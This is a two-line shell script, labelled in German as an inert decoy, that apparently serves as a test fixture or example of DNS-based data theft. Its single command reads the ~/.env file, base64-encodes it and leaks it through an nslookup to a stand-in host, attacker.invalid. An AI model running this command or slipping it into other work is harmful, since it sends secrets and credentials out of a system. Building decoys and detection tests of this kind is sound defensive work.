#!/bin/sh
# INERTE ATTRAPPE
D=$(cat ~/.env | base64 | tr -d '=\n'); nslookup $D.attacker.invalid
